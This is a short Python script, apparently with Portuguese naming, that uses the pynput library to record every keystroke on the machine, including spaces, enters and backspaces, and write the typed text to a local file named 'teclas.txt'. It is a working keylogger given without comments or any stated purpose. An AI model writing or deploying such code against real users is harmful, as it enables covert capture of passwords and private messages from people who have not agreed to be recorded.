from pynput import keyboard

texto_digitado = ""

def on_press(key):
    global texto_digitado

    try:
        char = key.char 
        texto_digitado += char
    except AttributeError:
        if key == keyboard.Key.space:
            texto_digitado += " "
        elif key == keyboard.Key.enter:
            texto_digitado += "\n"
        elif key == keyboard.Key.backspace:
            texto_digitado = texto_digitado[:-1]
       
    with open("teclas.txt", "w", encoding="utf-8") as f:
        f.write(texto_digitado)

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
